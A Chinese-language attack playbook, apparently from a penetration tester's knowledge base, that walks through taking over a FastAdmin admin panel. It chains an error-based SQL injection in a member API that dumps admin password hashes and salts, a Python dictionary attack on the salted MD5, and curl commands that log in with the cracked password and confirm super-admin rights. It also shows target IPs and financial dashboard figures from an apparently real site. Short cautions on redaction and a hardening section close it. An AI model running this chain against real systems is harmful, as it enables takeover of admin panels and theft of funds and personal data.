# FastAdmin fa_admin 口令离线还原 → 后台登录（弱凭据验证 → 后台管理员权限）

## 0. 这条打法解决什么
FastAdmin 后台管理员口令（`fa_admin.password`）是**加盐单轮 MD5**：
```
password = md5( md5(明文口令) + salt )
```
（FastAdmin `application/admin/library/Auth.php` 的 `hashPassword()`；salt 为 8 位随机串，单独存 `fa_admin.salt`。）

所以只要有任何一条能**读库**的路子拿到 `username / password / salt`，就可以在本地离线做凭据强度验证/字典命中，
再用命中口令走正常登录接口拿管理员会话——不需要命令执行、不需要伪造会话。
典型上游：会员接口报错型 SQL 注入（`fa_admin` 直接可读）、`fa_admin_log` 泄露、数据库备份、app_debug 页泄露的 DB 配置 + 弱库口令。

## 1. 取哈希（示例：同库 SQL 注入，非本条重点）
```
GET /api/v2/myConsignList?page=1&pagesize=20&status=1 AND extractvalue(1,concat(0x7e,(SELECT CONCAT_WS(0x7c,id,username,password,salt) FROM fa_admin LIMIT 1,1)))
Host: <HOST>
token: <任一自建会员 token>
```
报错回显形如 `XPATH syntax error: '~2|admin2|0842f62bad911ed91965...'`；
`extractvalue` 单次约 32 字符，长值用 `SUBSTR(...,offset,30)` 分段拼全 `password`（32 hex）与 `salt`。
（若不带 token，多数会员 API 会直接返回 `{"code":0,"msg":"token 过期,请重新登录。"}`，说明注入面需要任意登录态。）

判算法：`password` 是 32 位十六进制 → 上面的 MD5 方案；
若不是 32 hex（例如 `$2y$` 开头），说明启用了 bcrypt 变体，本条算法不适用，按 bcrypt 处理。

## 2. 离线还原口令
```python
import hashlib
salt = "<salt>"              # 从库内取
target = "<password 字段>"    # 从库内取（32 hex）

def h(p):                    # FastAdmin hashPassword
    return hashlib.md5(hashlib.md5(p.encode()).hexdigest().encode() + salt.encode()).hexdigest()

# 先做算法自检（重要）：用自己控制的账号的明文/库内值验证同一算法成立
assert h("<自建账号明文>") == "<该账号库内 hash>"

# 再拿管理员 hash 做字典比对
for p in open("wordlist.txt", encoding="utf-8"):
    p = p.strip()
    if p and h(p) == target:
        print("[HIT]", p)   # 命中后不要外传明文，报告里写 <REDACTED>
        break
```
字典优先级：`admin/123456`、`admin123`、`admin888`、`admin@123`、`<站点名>+年份`、6-8 位纯字母数字常见弱口令。
本类部署的管理员口令常常是短弱口令，几万条字典内即可命中；单轮 MD5 在 CPU 上也是每秒百万级，无需 GPU。

自检这一步不要省：命中一条后必须能用同一函数反算回库内值，否则先检查 salt 是否取全、是否取错行。

实测命中示例（值已脱敏，重测请现场取，不要复用旧值）：
```
md5('<REDACTED>')                     = 38a13638513aa14e2dbcad11abf05811
md5('38a13638513aa14e2dbcad11abf05811' + '<salt>') = <库内 password>   # 逐字节相等
```

## 3. 登录后台（关键：固定后端节点）

### 3.1 定位后台入口
FastAdmin 安装后会重命名入口文件（默认 `admin.php`，实际常为随机串）。
来源：`fa_admin_log` 里的 URL、nginx/apache 访问日志、前端静态资源引用、目录枚举。
判据：`GET /<ENTRY>.php/index/login` → 200 + `<title>登录</title>`（6KB 级）+ `Set-Cookie: PHPSESSID=...`。

### 3.2 先解析目标有几个 IP
```
getent ahostsv4 <HOST>
# 例：47.110.43.155 / 112.124.24.169
```
很多站是**多后端实例且 PHP session 不共享**。不固定节点时，取 token 的请求落到 A，POST 落到 B，
会出现「令牌数据无效」或登录后又跳回登录页。必须先 `--resolve` 固定一个节点。

### 3.3 取登录页 + CSRF token（同一节点）
```
curl -sk --noproxy '*' --http1.1 \
  --resolve <HOST>:443:<PIN_IP> \
  -c cj.txt 'https://<HOST>/<ENTRY>.php/index/login?url=%2F<ENTRY>.php%2Findex%2Findex' -o login.html

grep -oE 'name="__token__" value="[0-9a-f]+"' login.html
grep -oE 'PHPSESSID=[^;]+' cj.txt
```
FastAdmin 默认登录页**无图形验证码**（除非另装插件）；有 `__token__` 隐藏域是正常 CSRF 防护，按页面值原样回填即可。
**一次性**：同一个 `__token__` 用过一次就失效，报「令牌数据无效」时重新 GET 登录页即可，不是口令错。

### 3.4 提交登录（必须同一 PIN_IP、同一 cookie jar）
```
curl -sk --noproxy '*' --http1.1 \
  --resolve <HOST>:443:<PIN_IP> \
  -b cj.txt -c cj.txt \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-urlencode 'username=admin2' \
  --data-urlencode 'password=<口令>' \
  --data-urlencode '__token__=<上一步的 token>' \
  --data-urlencode 'keeplogin=1' \
  'https://<HOST>/<ENTRY>.php/index/login?url=%2F<ENTRY>.php%2Findex%2Findex'
```
成功判据（本轮实测为 JSON 响应，老版本可能是 HTML 成功页，两者都认）：
1. HTTP 200；
2. JSON 形如 `{"code":1,"msg":"登录成功!","data":{"url":"/<ENTRY>.php/index/index","id":2,"username":"admin2",...}}`；
   或老版本正文含 `<title>温馨提示</title>` 与 `<h1>登录成功!</h1>`；
3. `Set-Cookie: keeplogin=2|<86400>|<expire>|<md5>`（URL 编码形式）。
失败时正文是「用户名或密码不正确」或「令牌数据无效」——后者是节点/会话/一次性 token 问题，不是口令错。

### 3.5 复访管理员页面确认权限（别只信一次 200）
```
# 管理主页：菜单应含 管理员管理 / 管理员日志 / 角色组 / 系统配置
curl -sk --noproxy '*' --http1.1 --resolve <HOST>:443:<PIN_IP> \
  -b cj.txt 'https://<HOST>/<ENTRY>.php/index/index' -o adminidx.html

# 当前管理员身份与所属组（XHR 接口，返回 JSON）
curl -sk --noproxy '*' --http1.1 --resolve <HOST>:443:<PIN_IP> -b cj.txt \
  -H 'X-Requested-With: XMLHttpRequest' \
  'https://<HOST>/<ENTRY>.php/auth/admin/index?offset=0&limit=10&sort=id&order=desc'

# 角色组定义：rules='*' 即超级管理组
curl -sk --noproxy '*' --http1.1 --resolve <HOST>:443:<PIN_IP> -b cj.txt \
  -H 'X-Requested-With: XMLHttpRequest' \
  'https://<HOST>/<ENTRY>.php/auth/group/index?offset=0&limit=10'

# 控制台：只有管理员能看到的资金/运营统计
curl -sk --noproxy '*' --http1.1 --resolve <HOST>:443:<PIN_IP> \
  -b cj.txt 'https://<HOST>/<ENTRY>.php/dashboard/index' -o dash.html
```
`dashboard/index` 里回显「用户总余额 / 用户总充值 / 用户总提现 / 等待提现 / 市商总余额」
这类数据即可作为「管理员权限已实际取得」的最小证明量（比页面 200 更硬）。

## 4. 失败时的常见原因（按概率排序）
1. **没固定后端节点**：双 A 记录 + session 不共享。症状：`令牌数据无效`、登录成功后又跳登录页、同一 Cookie 时 200 时 302。
   处理：`--resolve` 固定一个 IP；单节点仍抖动就 302 后重试 1-2 次；换另一个 IP 试。
2. **`__token__` 与 PHPSESSID 不是同一次请求拿的，或该 token 已被用过**：必须同一个 cookie jar 先后 GET → POST；失败就重新 GET。
3. **口令没命中**：先做算法自检；确认 salt 没截断（`extractvalue` 30 字符分段时容易漏最后几位）。
4. **入口文件名不对**：404 / 默认 nginx 页说明名字错，回 `fa_admin_log` 或日志找真实入口。
5. **有验证码/登录频控**：装了登录插件时页面会出现 captcha 字段，此时需先解决验证码（曲线：找 `fa_admin_log` 里的入口+跳过后台登录直接看日志）。
6. **app_debug 关闭不影响本条**：本条不需要报错页，只需要能读库拿到哈希（注入侧若关 debug 需改盲注）。
7. **代理环境假阴性**：本机有 http_proxy 时务必 `--noproxy '*'`，否则拿到代理页或被改写。

## 5. 影响
- 普通会员（能登录会员 API 即可）→ 读库拿 `fa_admin` 哈希 → 离线还原弱口令 → **后台管理员会话**。
- 拿到后台后可继续：管理员管理（可改管理员口令/新建管理员）、用户管理（导出 PII、改余额）、提现审核队列、
  系统配置（支付通道/回调地址/风控开关），是资金类目标从「读数据」走向「能改数据」的标准跳板。
- 定级 critical：口令弱 + 盐单轮 MD5 + 哈希可经普通会员读取，三者叠加等于后台完全接管。

## 6. 加固视角（自查用）
- 管理员口令改强口令（≥12 位随机），并对 `fa_admin` 表做访问收敛（会员侧 SQL 不得可达）。
- 条件允许改用 `password_bcrypt`（bcrypt/password_hash），单轮加盐 MD5 不应再用于管理员口令。
- 后台入口随机化不等于安全，仍需 IP 白名单 / 二次认证 / 登录失败锁定。

## 7. task#243 复测补充：权限边界与角色字段证据（finding#575）

同一后台、同一 admin2 账号，本次从「普通会员 → SQL 注入读哈希 → 离线还原 → 后台登录」整链单发复现，
并补齐了**权限边界并排证据**与**角色字段**，以后写报告可直接按此取证：

1) 注入取数（三段拼接，`extractvalue` 每次约 32 字符）：
```
GET /api/v2/myConsignList?status=1%20AND%20extractvalue(1,concat(0x7e,(SELECT%20substr(password,1,20)%20FROM%20fa_admin%20WHERE%20id=2%20LIMIT%201)))&page=1&pagesize=20
header: token: <普通会员 token>
→ 500 ThinkPHP Debug 页：XPATH syntax error: '~<hash 前 20 位>'
再取 substr(password,21,12)、salt、username → 拼全 admin2 的 password(32 hex)+salt
```
2) 离线：`md5(md5(<REDACTED>)+<salt>)` 与库内 password 逐字节相等（算法自检另用自建账号做过）。
3) 后台成功回显（单发、JSON 版）：`{"code":1,"msg":"登录成功!","data":{"url":"/<ENTRY>.php/index/index","id":2,"username":"admin2","avatar":"/assets/img/avatar.png"}}`，并下发 `keeplogin=2|86400|<expire>|<md5>`。
4) **角色字段**（判据，不要只写“登录成功”）：
```
GET /<ENTRY>.php/auth/admin/index?offset=0&limit=10&sort=id&order=desc   (XHR)
→ {"total":2,"rows":[{"id":2,"username":"admin2","status":"normal","groups":"1","groups_text":"Admin group"},{"id":1,"username":"admin",...}]}

GET /<ENTRY>.php/auth/group/index?offset=0&limit=10   (XHR)
→ {"total":5,"rows":[{"id":1,"pid":0,"name":" 超级管理组","rules":"*","status":"normal"},...]}
```
即 admin2 所属 groups=1 为「超级管理组」、rules='*' → 全部后台权限（字段名以实测 JSON 为准）。
5) **仅管理员可见的数据**：`GET /<ENTRY>.php/dashboard/index` → 200 约 33KB，回显
`用户总余额 5707605.72 / 用户总充值 115272493.55 / 用户总提现 94282678.37 / 等待提现 1360 / 市商总余额 6949749.68`
（普通会员侧无任何对应接口）。
6) **双基线（并排写报告）**：
```
GET /<ENTRY>.php/index/index（不带后台会话）  → HTTP 302 Location: /<ENTRY>.php/index/login
GET /api/v1/my（普通号 A 的 token）           → {"uid":"<uid>","mobile":"<mobile>","auth":"0","is_merchants":"0","money":"0.0"}
GET /<ENTRY>.php/index/index（admin2 会话）   → HTTP 200「主页」
```
一条被 302 挡回、一条 200 进后台 + 角色 rules='*' + 资金统计，三件套同框即「真实权限边界跨越」的硬证据。

## 8. 取证注意
- 全文只做只读动作：注入取数、登录、读列表/统计。不要点「改余额/审批/删改」类按钮，避免影响真实资金数据。
- 明文口令、token、会话 Cookie 一律以 `<REDACTED>` 进报告与知识库；哈希/salt 只用于本地自检，不要外传。
- 全链单发（curl `--noproxy '*' --http1.1`，必要时 `--resolve` 固定节点），不要用扫描器/在线爆破服务打后台登录。